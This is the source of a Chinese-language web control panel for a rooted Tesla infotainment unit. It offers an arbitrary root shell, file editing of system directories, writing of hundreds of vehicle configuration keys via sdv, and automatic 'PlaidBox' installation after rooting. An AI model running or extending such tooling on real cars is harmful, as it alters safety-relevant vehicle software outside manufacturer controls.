<div id="p0" style="display:none">
<h4 style="margin:0 0 10px">车机 root 命令（B_66030）</h4>
<div class="chips" id="quickCmds">
<span class="chip" onclick="qcmd('id')">id</span><span class="chip" onclick="qcmd('uname -a')">uname -a</span><span class="chip" onclick="qcmd('uptime')">uptime</span><span class="chip" onclick="qcmd('df -h')">df -h</span><span class="chip" onclick="qcmd('free -m')">free -m</span><span class="chip" onclick="qcmd('ip -4 addr')">ip -4 addr</span><span class="chip" onclick="qcmd('ps | head -30')">ps | head -30</span><span class="chip" onclick="qcmd('/usr/local/bin/ldvs | head -20')">ldvs 前 20 行</span>
</div>
<div class="shrow">
<textarea id="sh" rows="1" placeholder="id; uname -a; ls -la /" autofocus></textarea>
<button class="clr" id="shc" onclick="clrSh()" title="清除输入">✕ 清除</button>
<button onclick="shellRun()">run</button>
</div>
<pre id="o">ready</pre>
<div class="foot" style="margin:6px 0 0">每次 USB 插入后，检测到车机 root 成功（agent 写入启动标记）会自动执行一次 PlaidBox 安装；下面的按钮仍可手动重装。</div>
<div class="bar" style="margin-top:12px">
<button class="btn pri" id="pbi" style="padding:9px 14px;border-radius:6px;border:1px solid #2a8f62;background:#1f6f4a;color:#fff;cursor:pointer" onclick="installPlaidBox()">安装 PlaidBox</button>
<button class="btn" id="pbr" style="padding:9px 14px;border-radius:6px;border:1px solid #444;background:#2a2a2a;color:#ddd;cursor:pointer" onclick="pbLog()">刷新安装日志</button>
<span id="pbst" class="st" style="margin:0;flex:1 1 100%"></span>
</div>
<pre id="pblog" style="min-height:100px">PlaidBox 日志：未开始</pre>
</div>
<div id="p1" style="display:none">
<div class="bar">
<input id="q" placeholder="搜索键名 / 中文说明 / 模块" oninput="filt()"><button class="btn" title="清除搜索" onclick="$('q').value='';filt();$('q').focus()">✕</button>
<select id="mf" onchange="filt()"></select>
<button class="btn pri" id="ra" onclick="readAll()">读取全部当前值</button>
<label class="chk"><input type="checkbox" id="oc" onchange="filt()"> 只看已改</label>
<button class="btn" id="rball" onclick="restoreAll()">还原全部已改</button>
</div>
<div class="st" id="st">点击「读取全部当前值」从车机拉取 335 项当前值（约 0.5~1 分钟，可边读边看）；第一次读到的值自动记为初读值并保存在浏览器，之后与初读值不同会标记「已改」，可单项或全部还原</div>
<div class="meta"><span id="cnt"></span><span id="cnt2"></span></div>
<div id="list"></div>
<div class="foot">每项写入：/usr/local/bin/sdv '键名' '值'，随后 ldvs 回读；/cmd 通道单次命令上限 4000 字节（命令区已扩到 8 扇区），写入值过长会被拒绝。命令往返约 1~2 秒/次。默认值来自 TeslaCarManager-Kit catalog.tsv（覆盖 320 项，其中 318 项在可改列表内）；初读值基线保存在本浏览器 localStorage。已锁定禁止修改：FEATURE_suspendFullSelfDriving（暂停FSD），界面无写入按钮，/cmd 也会拒绝带 sdv 的写入命令。</div>
</div>
<div id="p2" style="display:none">
<div class="bar">
<input id="q2" placeholder="搜索键名 / 中文说明 / 模块" oninput="a2Filt()"><button class="btn" title="清除搜索" onclick="$('q2').value='';a2Filt();$('q2').focus()">✕</button>
<select id="mf2" onchange="a2Filt()"></select>
<button class="btn pri" onclick="a2Refresh()">刷新当前 20 条</button>
<span class="m" id="a2info"></span>
</div>
<div class="st" id="st2">仅在本页签可见时读取当前可视窗口 20 条；滑动到新位置会读取新进入窗口的项（已读过的项自动缓存，点「刷新当前 20 条」强制重读）</div>
<div id="sc2" class="vsc"><div id="sp2" class="vscinner"><div id="win2"></div></div></div>
</div>
<div id="p3">
<div class="card">
<h2>车机信息 <span class="stats" id="infoTime"></span></h2>
<div class="hint">通过 root agent 实时读取：内核、运行时间、内存、磁盘、监听端口、sshd/ldvs/sdv 是否存在、系统版本、ssh_setup.log / revwatch.log 尾部。</div>
<div class="row" style="margin-bottom:12px;background:none;border:none;padding:0"><button class="btn pri" id="btnInfo" onclick="loadInfo()">↻ 读取车机信息</button><span class="stats">两条命令，约 2~4 秒</span></div>
<div id="infoGrid" class="grid2"><div class="loading">点击「读取车机信息」后显示</div></div>
</div>
<div class="card">
<h2>使用说明</h2>
<div class="kv">
<span class="kk">配置开关</span><span>读取 <code class="inline">/usr/local/bin/ldvs</code> 当前值；点开/关或输入后经 <code class="inline">sdv &lt;键&gt; &lt;值&gt;</code> 写入并回读校验。首次读取自动保存初读值，可单项或全部「还原」。</span>
<span class="kk">命令终端</span><span>经 root agent 执行，非交互式；发送新命令会立即取消上一条等待并中断车机上仍在跑的命令。命令通道已扩到 8 扇区（单条 ≤4000 字节），输出上限 16KB/次。</span>
<span class="kk">文件管理</span><span>浏览目录、打开并编辑文本文件；保存前自动备份为 <code class="inline">原名.bak-时间戳</code>，可分块读/写/下载。受 /cmd 吞吐限制，单文件上限约 256 KB。</span>
<span class="kk">操作记录</span><span>配置变更、文件保存、命令历史只保存在本浏览器 localStorage，不上传。</span>
<span class="kk">安全</span><span>车机侧操作均影响真实车辆，改配置前想清楚；已锁定项禁止写入。</span>
</div>
</div>
</div>
<div id="p4" style="display:none">
<div class="card">
<h2>文件管理</h2>
<div class="hint">左侧浏览目录，点击文件在右侧打开编辑。保存前自动备份原文件为 <code class="inline">文件名.bak-YYYYmmdd-HHMMSS</code>。单文件建议 ≤ 256 KB（/cmd 每趟 1~2 秒，读写按 10KB 读块 / 2.5KB 写块分块）；二进制文件只读预览，可下载。</div>
<div class="fs-bar">
<button class="btn sm" id="btnFsUp" onclick="fsList(FS.parent||'/')">↑ 上一级</button>
<input type="text" id="fsPath" placeholder="/home/tesla" spellcheck="false">
<button class="btn sm pri" onclick="fsList($('fsPath').value.trim()||'/')">打开</button>
<span class="stats">快捷：</span>
<span class="chip" onclick="fsList('/')">/</span><span class="chip" onclick="fsList('/home/tesla')">/home/tesla</span><span class="chip" onclick="fsList('/root')">/root</span><span class="chip" onclick="fsList('/tmp')">/tmp</span><span class="chip" onclick="fsList('/etc')">/etc</span><span class="chip" onclick="fsList('/usr/local/bin')">/usr/local/bin</span>
</div>
<div class="fs-grid">
<div class="fs-panel">
<div class="fs-head"><span id="fsHeadPath">/</span><span id="fsHeadCount"></span></div>
<div class="fs-list" id="fsList"><div class="loading">选择目录后点「打开」</div></div>
</div>
<div class="fs-panel">
<div class="fs-head"><span id="fileHead">未打开文件</span><span id="fileMeta"></span></div>
<textarea class="editor" id="fileContent" spellcheck="false" disabled placeholder="← 在左侧点击一个文件"></textarea>
<div class="editor-foot">
<span class="meta" id="fileFoot">保存前会自动备份</span>
<button class="btn sm" id="btnFileReload" onclick="if(CURFILE) openFile(CURFILE.path)" disabled>重新加载</button>
<button class="btn sm" id="btnFileDownload" onclick="downloadFile()" disabled>下载</button>
<button class="btn sm pri" id="btnFileSave" onclick="saveFile()" disabled>保存并备份</button>
</div>
</div>
</div>
</div>
</div>
<div id="p5" style="display:none">
<div class="card">
<h2>操作记录 <button class="btn sm" style="margin-left:auto" onclick="renderLogs()">↻ 刷新</button><button class="btn sm" onclick="clearLogs()">清空</button></h2>
<div class="hint">配置变更、文件保存与命令历史保存在本浏览器 localStorage，重新刷机/换浏览器不会丢；点「清空」可重置。</div>
<h3>配置变更</h3><div class="log-wrap" id="logChanges"></div>
<h3>文件保存</h3><div class="log-wrap" id="logFiles"></div>
<h3>命令历史（最近 80 条）</h3><div class="log-wrap" id="logCmds"></div>
</div>
</div>
</div>
<script>
const LOCKED=["FEATURE_suspendFullSelfDriving"];
const CFG=)HTML";

static const char UI_BOTTOM[] = R"HTML(;
const N=CFG.length,itemBy={},rowEl={},V={},MISS={},busyK={};
CFG.forEach(x=>{itemBy[x[0]]=x;});
const $=id=>document.getElementById(id);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function esc(s){return String(s).replace(/[&<>"]/g,c=>({"&":"&amp;","<":"&lt;",">":"&gt;","\"":"&quot;"}[c]));}
function bytes(s){return new TextEncoder().encode(s).length;}
let q=Promise.resolve();
function enqueue(fn){const p=q.then(fn,fn);q=p.then(()=>{},()=>{});return p;}
function st(s,err){const e=$("st");e.textContent=s;e.style.color=err?"#f77":"#fa6";}
const BKEY="lvm335_base_v1";
let B={};
try{ B=JSON.parse(localStorage.getItem(BKEY)||"{}")||{}; }catch(e){ B={}; }
function saveB(){ try{ localStorage.setItem(BKEY,JSON.stringify(B)); }catch(e){} }
const has=(o,k)=>Object.prototype.hasOwnProperty.call(o,k);
let reading=false,restoring=false;
let GEN=0,SHELL_BUSY=false;
async function sendCmd(cmd,gen){
 const n=bytes(cmd);
 if(n>4000) throw new Error("命令 "+n+" 字节，超过 4000 字节上限");
 const isShell=gen!==undefined;
 if(isShell){ gen=gen; } else { if(SHELL_BUSY) throw new Error("命令终端正在执行，后台命令已暂停"); gen=GEN; }
 let r;
 try{ r=await fetch("/cmd",{method:"POST",headers:{"Content-Type":"text/plain"},body:cmd}); }catch(e){ throw new Error("发送失败 "+e); }
 if(!r.ok) throw new Error("HTTP "+r.status);
 const t=await r.text();
 const m=t.match(/ok id=(\d+)/);
 if(!m) throw new Error("命令被拒绝: "+t.trim());
 const id=m[1];
 for(;;){
  if(gen!==GEN) throw new Error("已取消（有新命令发出）");
  if(!isShell&&SHELL_BUSY) throw new Error("命令终端正在执行，后台命令已暂停");
  await sleep(400);
  if(gen!==GEN) throw new Error("已取消（有新命令发出）");
  if(!isShell&&SHELL_BUSY) throw new Error("命令终端正在执行，后台命令已暂停");
  let o;
  try{ o=await (await fetch("/out",{cache:"no-store"})).text(); }catch(e){ continue; }
  const h=o.match(/^STATUS=(\w+)\nID=(\d+)\nRC=(-?\d+)\nLEN=(\d+)\n---\n?/);
  if(h && h[1]==="done" && h[2]===id) return {rc:+h[3],out:o.slice(h[0].length)};
 }
}

function pick(out,k){
 for(const ln of out.split(/\r?\n/)){
  const i=ln.indexOf(",");
  if(i>0 && ln.slice(0,i).trim()===k) return {ok:true,val:ln.slice(i+1).replace(/\r$/,"")};
 }
 return {ok:false,val:""};
}
function makeBatches(keys){
 const pre="/usr/local/bin/ldvs|grep -E '^(",suf="),'",max=470,base=pre.length+suf.length;
 const out=[];let cur=[];
 for(const k of keys){
  const add=k.length+(cur.length?1:0);
  if(cur.length && base+cur.join("|").length+add>max){out.push(cur);cur=[];}
  cur.push(k);
 }
 if(cur.length) out.push(cur);
 return {pre,suf,bs:out};
}
function valText(k){
 const v=V[k];
 if(v===undefined) return "未读取";
 if(v===null) return "车机无此项";
 if(v==="") return "（空）";
 if(itemBy[k][1]===1){
  const l=v.trim().toLowerCase();
  if(l==="true") return "开 (true)";
  if(l==="false") return "关 (false)";
 }
 return v;
}
function normV(k,v){
 if(v==null) return null;
 const s=String(v).trim();
 return itemBy[k][1]===1?s.toLowerCase():s;
}
function isChanged(k){
 if(!has(B,k)||!has(V,k)||V[k]==null) return false;
 return normV(k,V[k])!==normV(k,B[k]);
}
function updChgCnt(){
 let n=0;for(const x of CFG) if(isChanged(x[0])) n++;
 $("cnt2").textContent="已改 "+n+" 项 · 初读值基线 "+Object.keys(B).length+" 项";
}
function upd(k){
 const r=rowEl[k];if(!r) return;
 const ve=r.querySelector(".v");
 ve.textContent=valText(k);
 ve.className="v"+(V[k]===undefined||V[k]===null?" un":"");
 const bv=r.querySelector(".bv");
 if(has(B,k)){ bv.textContent=B[k]===""?"（空）":B[k]; bv.className="bv"; }
 else { bv.textContent="未记录"; bv.className="bv un"; }
 const chg=isChanged(k);
 r.classList.toggle("chg",chg);
 r.querySelector(".chg").style.display=chg?"":"none";
 const rs=r.querySelector('[data-a="rs"]');
 if(rs) rs.disabled=!chg||!!busyK[k];
 if(itemBy[k][1]===1){
  const l=(V[k]||"").trim().toLowerCase();
  const bon=r.querySelector('[data-a="on"]'),boff=r.querySelector('[data-a="off"]');
  if(bon&&boff){
   bon.classList.toggle("b-sel",V[k]!=null && l==="true");
   boff.classList.toggle("b-sel",V[k]!=null && l==="false");
  }
 }else{
  const inp=r.querySelector('[data-a="in"]');
  if(inp&&V[k]!=null && document.activeElement!==inp) inp.value=V[k];
 }
 updChgCnt();
 if($("oc").checked) filt();
}
function build(){
 let mods=[],h="";
 for(const x of CFG) if(mods.indexOf(x[2])<0) mods.push(x[2]);
 mods.sort();
 $("mf").innerHTML='<option value="">全部模块</option>'+mods.map(m=>'<option value="'+esc(m)+'">'+esc(m)+'</option>').join("");
 for(const x of CFG){
  const k=x[0],t=x[1],mo=x[2],d=x[3],df=x[4]||"";
  const lk=LOCKED.indexOf(k)>=0;
  const ops=lk
   ?'<span class="lk">🔒 已锁定 · 禁止修改</span><button class="btn" data-a="rd">读</button>'
   :(t===1
   ?'<button class="btn b-on" data-a="on">开 true</button><button class="btn b-off" data-a="off">关 false</button>'
   :'<input data-a="in" placeholder="新值" spellcheck="false"><button class="btn pri" data-a="set">应用</button>')+'<button class="btn" data-a="rd">读</button>'+(lk?'':'<button class="btn" data-a="rs" disabled>还原</button>');
  h+='<div class="row'+(lk?' locked':'')+'" data-k="'+esc(k)+'" data-t="'+t+'"><div class="k">'+esc(k)+'</div>'
    +'<div class="d">'+esc(d)+' <span class="m">'+esc(mo)+'</span></div>'
    +'<div class="v un">未读取</div>'
    +'<div class="b">默认值：<span class="dv">'+esc(df||"—")+'</span>　初读值：<span class="bv un">未记录</span><span class="chg" style="display:none">已改</span></div>'
    +'<div class="ops">'+ops+'</div></div>';
 }
 $("list").innerHTML=h;
 $("list").querySelectorAll(".row").forEach(r=>{rowEl[r.dataset.k]=r;});
 for(const x of CFG) upd(x[0]);
 filt();
}
function filt(){
 const kw=$("q").value.trim().toLowerCase(),mo=$("mf").value,oc=$("oc").checked;let n=0;
 for(const x of CFG){
  const k=x[0],hit=(!mo||x[2]===mo)&&(!oc||isChanged(k))&&(!kw||k.toLowerCase().indexOf(kw)>=0||x[3].toLowerCase().indexOf(kw)>=0||x[2].toLowerCase().indexOf(kw)>=0);
  rowEl[k].style.display=hit?"":"none";
  if(hit) n++;
 }
 $("cnt").textContent="显示 "+n+" / "+N+" 项可改配置";
 updChgCnt();
}
function tab(i){
 curTab=i;
 for(let n=0;n<6;n++){ const p=$("p"+n),b=$("tb"+n); if(p) p.style.display=i===n?"":"none"; if(b) b.className=i===n?"on":""; }
 if(i===1 && !reading && Object.keys(V).length===0) readAll();
 if(i===2) a2Show(); else a2Hide();
 if(i===3 && !infoLoaded) loadInfo();
 if(i===4) fsInit();
 if(i===5) renderLogs();
 fixHdr();
}
let infoLoaded=false;
let curTab=0;
const A=ALLROWS.split("\n").filter(l=>l.length>0).map(l=>{const p=l.split("\t");return {k:p[0],t:+p[1],m:ALLM[+p[2]]||"",d:p[3]||"",df:p[4]||""};});
const AN=A.length,RH=88,WIN=20,AT={0:"只读",1:"开关",2:"改值",3:"锁定"};
const A2={start:0,pump:false,pending:false,cache:{},pos:{},view:[],loading:{}};
function a2MakeIndex(){
 const kw=$("q2").value.trim().toLowerCase(),mo=$("mf2").value;
 const v=[],pos={};
 for(let i=0;i<AN;i++){
  const x=A[i];
  if(mo&&x.m!==mo) continue;
  if(kw&&x.k.toLowerCase().indexOf(kw)<0&&x.d.toLowerCase().indexOf(kw)<0&&x.m.toLowerCase().indexOf(kw)<0) continue;
  pos[x.k]=v.length;v.push(i);
 }
 A2.view=v;A2.pos=pos;
}
function a2Filt(){
 a2MakeIndex();
 $("sc2").scrollTop=0;
 A2.loading={};
 a2Render();
 if(curTab===2){
  a2Set("筛选结果 "+A2.view.length+" 项；仅在本页签刷新当前 20 条…");
  a2Kick();
 }
}
function a2Init(){
 const mods=ALLM.slice().sort();
 $("mf2").innerHTML='<option value="">全部模块</option>'+mods.map(m=>'<option value="'+esc(m)+'">'+esc(m)+'</option>').join("");
 a2MakeIndex();
}
function a2Vis(){
 const out=[],n=A2.view.length;
 for(let p=A2.start;p<A2.start+WIN&&p<n;p++) out.push(A[A2.view[p]]);
 return out;
}
function a2Val(k){
 if(!has(A2.cache,k)) return {t:A2.loading[k]?"读取中…":"未读取",un:true};
 const v=A2.cache[k];
 if(v===null) return {t:"车机无此项",un:true};
 if(v==="") return {t:"（空）",un:false};
 return {t:v,un:false};
}
function a2RowHTML(p){
 const oi=A2.view[p],x=A[oi],v=a2Val(x.k);
 return '<div class="arow" data-i="'+p+'" style="top:'+((p-A2.start)*RH)+'px">'
  +'<div class="ak"><span class="ai">#'+(oi+1)+'</span>'+esc(x.k)+'</div>'
  +'<div class="ad">'+esc(x.d)+' <span class="m">'+esc(x.m)+'</span> <span class="m">'+AT[x.t]+'</span></div>'
  +'<div class="av"><span class="avv'+(v.un?" un":"")+'">'+esc(v.t)+'</span><span class="avd">　默认值：'+esc(x.df||"—")+'</span></div></div>';
}
function a2Info(){
 const n=A2.view.length;let got=0;
 for(let p=A2.start;p<A2.start+WIN&&p<n;p++) if(has(A2.cache,A[A2.view[p]].k)) got++;
 $("a2info").textContent="显示 "+n+" / "+AN+" 项"+(n?" · 第 "+(A2.start+1)+"–"+Math.min(n,A2.start+WIN)+" · 本窗口已读 "+got+"/"+Math.min(WIN,n):"");
}
function a2Render(){
 const sc=$("sc2"),n=A2.view.length;
 const s=n?Math.max(0,Math.min(Math.max(0,n-WIN),Math.floor(sc.scrollTop/RH))):0;
 A2.start=s;
 let h="";
 for(let p=s;p<s+WIN&&p<n;p++) h+=a2RowHTML(p);
 if(!n) h='<div class="empty2">没有匹配的配置项</div>';
 $("win2").style.top=(s*RH)+"px";
 $("win2").innerHTML=h;
 $("sp2").style.height=(n*RH)+"px";
 a2Info();
}
function a2UpdRow(k){
 const p=A2.pos[k];
 if(p===undefined||p<A2.start||p>=A2.start+WIN) return;
 const el=$("win2").querySelector('.arow[data-i="'+p+'"]');
 if(!el) return;
 const v=a2Val(k),e=el.querySelector(".avv");
 e.textContent=v.t;e.className="avv"+(v.un?" un":"");
 a2Info();
}
function a2Mark(k,on){
 if(on) A2.loading[k]=1; else delete A2.loading[k];
 a2UpdRow(k);
}
function a2Set(s,err){const e=$("st2");e.textContent=s;e.style.color=err?"#f77":"#fa6";}
function a2Show(){
 a2Render();
 const n=A2.view.length;
 a2Set(n?("当前显示第 "+(A2.start+1)+"–"+Math.min(n,A2.start+WIN)+" 项（筛选后 "+n+" 项），仅在本页签刷新当前 20 条…"):"筛选结果为空",!n);
 a2Kick();
}
function a2Hide(){
 A2.pending=false;
 a2Set("已离开本页签，已停止刷新（重新进入后继续读取当前可视 20 条）");
}
function a2Kick(){
 if(curTab!==2) return;
 if(A2.pump){ A2.pending=true; return; }
 if(!a2Vis().some(x=>!has(A2.cache,x.k))){ a2Info(); return; }
 A2.pump=true;A2.pending=false;
 enqueue(()=>a2Pump());
}
async function a2Pump(){
 try{
  while(curTab===2){
   const vis=a2Vis();
   const miss=vis.filter(x=>!has(A2.cache,x.k));
   if(!miss.length) break;
   const mb=makeBatches(miss.map(x=>x.k));
   const curKeys={};
   vis.forEach(x=>{curKeys[x.k]=1;});
   const sendKeys=mb.bs[0].filter(k=>curKeys[k]&&!has(A2.cache,k));
   if(!sendKeys.length) continue;
   const cmd=mb.pre+sendKeys.join("|")+mb.suf;
   if(bytes(cmd)>480) throw new Error("批量命令超过 480 字节");
   sendKeys.forEach(k=>a2Mark(k,true));
   a2Set("正在读取当前窗口：本批 "+sendKeys.length+" 项（窗口待读 "+miss.length+" 项）…");
   let r;
   try{ r=await sendCmd(cmd); }
   catch(e){ a2Set("读取失败："+e.message,true); sendKeys.forEach(k=>a2Mark(k,false)); break; }
   const want={},hit={};sendKeys.forEach(k=>{want[k]=1;});
   for(const ln of r.out.split(/\r?\n/)){
    const i=ln.indexOf(",");if(i<=0) continue;
    const k=ln.slice(0,i).trim();
    if(want[k]){A2.cache[k]=ln.slice(i+1).replace(/\r$/,"");hit[k]=1;}
   }
   sendKeys.forEach(k=>{if(!hit[k]) A2.cache[k]=null;delete A2.loading[k];a2UpdRow(k);});
   a2Info();
  }
  if(curTab===2) a2Set("当前窗口已读取完毕（点「刷新当前 20 条」可强制重读，滑动后自动读取新进入窗口的项）");
 }catch(e){
  if(curTab===2) a2Set("读取异常："+e.message,true);
 }finally{
  A2.pump=false;
  if(A2.pending&&curTab===2){ A2.pending=false; a2Kick(); }
 }
}
function a2Refresh(){
 if(curTab!==2) return;
 a2Vis().forEach(x=>{ delete A2.cache[x.k]; delete A2.loading[x.k]; });
 a2Render();
 a2Set("已清除当前 20 条缓存，重新读取…");
 a2Kick();
}
(function(){
 const sc=$("sc2");let raf=0;
 sc.addEventListener("scroll",()=>{
  if(curTab!==2||raf) return;
  raf=requestAnimationFrame(()=>{
   raf=0;
   if(curTab!==2) return;
   const n=A2.view.length;
   const s=n?Math.max(0,Math.min(Math.max(0,n-WIN),Math.floor(sc.scrollTop/RH))):0;
   if(s!==A2.start){ a2Render(); a2Kick(); a2Info(); }
  });
 });
})();
async function readKeys(keys){
 const mb=makeBatches(keys);let done=0,found=0,bdirty=false;
 for(const b of mb.bs){
  st("读取中 "+done+"/"+mb.bs.length+" 批，已取得 "+found+" 项…");
  const r=await sendCmd(mb.pre+b.join("|")+mb.suf);
  const want={},hit={};
  b.forEach(k=>{want[k]=1;});
  for(const ln of r.out.split(/\r?\n/)){
   const i=ln.indexOf(",");
   if(i<=0) continue;
   const k=ln.slice(0,i).trim();
   if(want[k]){V[k]=ln.slice(i+1).replace(/\r$/,"");hit[k]=1;found++;if(!has(B,k)){B[k]=V[k];bdirty=true;}upd(k);}
  }
  if(bdirty){saveB();bdirty=false;}
  b.forEach(k=>{if(!hit[k]){V[k]=null;upd(k);}});
  done++;
 }
 return found;
}
function readAll(){
 if(reading||restoring) return;
 reading=true;$("ra").disabled=true;$("rball").disabled=true;$("list").style.opacity="0.6";$("list").style.pointerEvents="none";
 enqueue(async()=>{
  try{ const f=await readKeys(CFG.map(x=>x[0])); st("读取完成：取得 "+f+" / "+N+" 项当前值"); }
  catch(e){ st("读取中断："+e.message+"（已读到的项保留显示）",true); }
  finally{ reading=false;$("ra").disabled=false;$("rball").disabled=false;$("list").style.opacity="";$("list").style.pointerEvents="";updChgCnt();if($("oc").checked) filt(); }
 });
}
function readOne(k){
 if(busyK[k]||reading||restoring) return;
 busyK[k]=1;upd(k);
 enqueue(async()=>{
  try{ st("读取 "+k+" …"); const r=await sendCmd("/usr/local/bin/ldvs|grep -E '^"+k+",'"); const p=pick(r.out,k); if(p.ok&&!has(B,k)){B[k]=p.val;saveB();} V[k]=p.ok?p.val:null; upd(k); st(p.ok?"已读取 "+k+" = "+p.val+(isChanged(k)?"（与初读值不同，已改）":""):"车机无此项："+k,!p.ok); }
  catch(e){ st("读取失败 "+k+"："+e.message,true); }
  finally{ delete busyK[k];upd(k); }
 });
}
function sq(s){return "'"+String(s).replace(/'/g,"'\\''")+"'";}
async function doWrite(k,val){
 if(LOCKED.indexOf(k)>=0){ st("已锁定，禁止修改："+k,true); return false; }
 const oldv=(V[k]==null?(has(B,k)?B[k]:""):V[k]);
 if(!has(B,k)){
  try{
   st("先读取 "+k+" 当前值作为初读值…");
   const r0=await sendCmd("/usr/local/bin/ldvs|grep -E '^"+k+",'");
   const p0=pick(r0.out,k);
   if(p0.ok){B[k]=p0.val;saveB();V[k]=p0.val;upd(k);}
  }catch(e){}
 }
 st("正在写入 "+k+" = "+val+" …");
 const cmd="/usr/local/bin/sdv "+sq(k)+" "+sq(val)+";echo RC=$?";
 const r=await sendCmd(cmd);
 const m=r.out.match(/(?:^|\n)RC=(\d+)/);
 if(!m||m[1]!=="0"){const note="sdv rc="+(m?m[1]:"?")+" "+(r.out||"").trim();st("写入失败 "+k+"：rc="+(m?m[1]:"?")+" "+(r.out||"").trim(),true);addLog("changes",{ts:nowTs(),key:k,old:oldv,new:val,result:"fail",note:note});return false;}
 st("sdv 返回 0，正在回读 "+k+" …");
 const rr=await sendCmd("/usr/local/bin/ldvs|grep -E '^"+k+",'");
 const p=pick(rr.out,k);
 if(!p.ok){V[k]=null;upd(k);st("已执行写入，但 ldvs 回读不到 "+k+"（车机可能无此项或已还原）",true);addLog("changes",{ts:nowTs(),key:k,old:oldv,new:val,result:"fail",note:"ldvs 回读不到"});return false;}
 V[k]=p.val;upd(k);
 if(p.val.trim().toLowerCase()===val.trim().toLowerCase()){st("已写入并回读确认："+k+" = "+p.val+(isChanged(k)?"（已改，可还原）":""));addLog("changes",{ts:nowTs(),key:k,old:oldv,new:val,result:"ok",note:"sdv rc=0 回读="+p.val});return true;}
 st("已写入，但回读值为 "+p.val+"（与目标 "+val+" 不同，可能被车机自动还原）",true);addLog("changes",{ts:nowTs(),key:k,old:oldv,new:val,result:"fail",note:"回读="+p.val+" 与目标不同"});
 return true;
}
function writeKey(k,val){
 const it=itemBy[k];if(!it||busyK[k]||reading||restoring) return;
 if(LOCKED.indexOf(k)>=0){ st("已锁定，禁止修改："+k,true); return; }
 if(it[1]===1){val=val==="true"?"true":"false";}
 else{
  val=String(val==null?"":val);
  if(val.length===0){st("sdv 不支持写入空值",true);return;}
  if(/[\r\n\u0000]/.test(val)){st("值不能包含换行或控制字符",true);return;}
 }
 const cmd="/usr/local/bin/sdv "+sq(k)+" "+sq(val)+";echo RC=$?";
 if(bytes(cmd)>3960){st("值太长：完整命令 "+bytes(cmd)+" 字节，超过 3960 字节上限（/cmd 通道限 4000 字节）",true);return;}
 busyK[k]=1;upd(k);
 enqueue(async()=>{
  try{ await doWrite(k,val); }
  catch(e){ st("写入异常 "+k+"："+e.message,true); }
  finally{ delete busyK[k];upd(k); }
 });
}
function restoreAll(){
 if(reading||restoring) return;
 const ks=CFG.map(x=>x[0]).filter(k=>isChanged(k)&&LOCKED.indexOf(k)<0);
 if(!ks.length){ st("当前没有已改项可还原"); return; }
 if(!confirm("确认还原 "+ks.length+" 项已改配置？\n\n将逐项用 sdv 写回初读值并回读校验，每项约 2 秒。")) return;
 restoring=true;
 $("rball").disabled=true;$("ra").disabled=true;
 $("list").style.opacity="0.6";$("list").style.pointerEvents="none";
 enqueue(async()=>{
  let ok=0,fail=0;
  try{
   for(const k of ks){
    if(!isChanged(k)) continue;
    busyK[k]=1;upd(k);
    try{
     st("还原中 ("+(ok+fail+1)+"/"+ks.length+")："+k+" …");
     const r=await doWrite(k,B[k]);
     if(r) ok++; else fail++;
    }catch(e){ fail++; st("还原异常 "+k+"："+e.message,true); }
    finally{ delete busyK[k];upd(k); }
   }
  }finally{
   restoring=false;$("rball").disabled=false;$("ra").disabled=false;
   $("list").style.opacity="";$("list").style.pointerEvents="";
   updChgCnt();if($("oc").checked) filt();
   st("还原完成：成功 "+ok+" 项，失败 "+fail+" 项"+(fail?"（失败项仍保留为已改）":""),fail>0);
  }
 });
}
$("list").addEventListener("click",e=>{
 const b=e.target.closest("button");if(!b) return;
 const row=b.closest(".row"),k=row.dataset.k,a=b.dataset.a;
 if(a==="rd"){readOne(k);return;}
 if(a==="rs"){if(has(B,k)) writeKey(k,B[k]);return;}
 if(a==="on"||a==="off"){
  const val=a==="on"?"true":"false";
  const cur=(V[k]||"").trim().toLowerCase();
  if(V[k]!=null&&cur===val){st(k+" 已经是 "+val);return;}
  writeKey(k,val);return;
 }
 if(a==="set"){writeKey(k,row.querySelector('[data-a="in"]').value);}
});
$("list").addEventListener("keydown",e=>{
 if(e.key!=="Enter") return;
 const inp=e.target.closest('[data-a="in"]');if(!inp) return;
 e.preventDefault();
 writeKey(inp.closest(".row").dataset.k,inp.value);
});
function growSh(){
 const i=$("sh");
 i.style.height="auto";
 const mh=Math.round(window.innerHeight*0.4);
 i.style.height=Math.min(i.scrollHeight,mh)+"px";
}
function clrSh(){const i=$("sh");i.value="";growSh();i.focus();}
function qcmd(c){ $("sh").value=c; growSh(); shellRun(); }
function shellRun(){
 const c=$("sh").value.trim();if(!c) return;
 const o=$("o");
 GEN++; const gen=GEN; SHELL_BUSY=true;
 o.textContent="# "+c+"\n正在执行…";
 const t0=Date.now();
 (async()=>{
  try{
   const r=await sendCmd(c,gen);
   if(gen!==GEN) return;
   SHELL_BUSY=false;
   const ms=Date.now()-t0;
   o.textContent="# "+c+"\n"+(r.out||"")+"\n— 退出码 "+r.rc+" · 耗时 "+ms+" ms";
   addLog("cmds",{ts:nowTs(),cmd:c,rc:r.rc,ms});
  }catch(e){
   if(gen===GEN){ SHELL_BUSY=false; o.textContent="# "+c+"\nerror: "+e.message; }
  }
 })();
}
$("sh").addEventListener("keydown",e=>{if(e.key==="Enter"&&!e.shiftKey){e.preventDefault();shellRun();}});
$("sh").addEventListener("input",growSh);
window.addEventListener("resize",growSh);
function pbShowLog(out){
 $("pblog").textContent=(out&&out.trim().length>0)?out:"(日志为空 / 尚未生成)";
}
function pbLog(){
 if(SHELL_BUSY){ $("pbst").textContent="命令终端执行中，稍后再刷新安装日志"; return; }
 enqueue(async()=>{
  $("pbst").textContent="正在读取 /tmp/pb.log …";
  try{ const r=await sendCmd("tail -c 4000 /tmp/pb.log"); pbShowLog(r.out); $("pbst").textContent="日志已刷新 "+new Date().toLocaleTimeString(); }
  catch(e){ $("pbst").textContent="读取失败："+e.message; }
 });
}
let pbWatch={t:null,last:"",same:0,busy:false};
function pbWatchStop(msg){
 if(pbWatch.t){ clearInterval(pbWatch.t); pbWatch.t=null; }
 if(msg) $("pbst").textContent=msg;
}
function pbWatchTick(){
 if(!pbWatch.t||pbWatch.busy||SHELL_BUSY) return;
 pbWatch.busy=true;
 enqueue(async()=>{
  try{
   if(!pbWatch.t) return;
   const r=await sendCmd("tail -c 4000 /tmp/pb.log");
   const txt=(r.out&&r.out.trim().length>0)?r.out:"";
   if(txt!==pbWatch.last){ pbWatch.last=txt; pbWatch.same=0; pbShowLog(txt); $("pbst").textContent="正在自动刷新安装日志 "+new Date().toLocaleTimeString(); }
   else { pbWatch.same++; if(pbWatch.same>=5) pbWatchStop("安装日志自动刷新结束（可点「刷新安装日志」手动再看）"); }
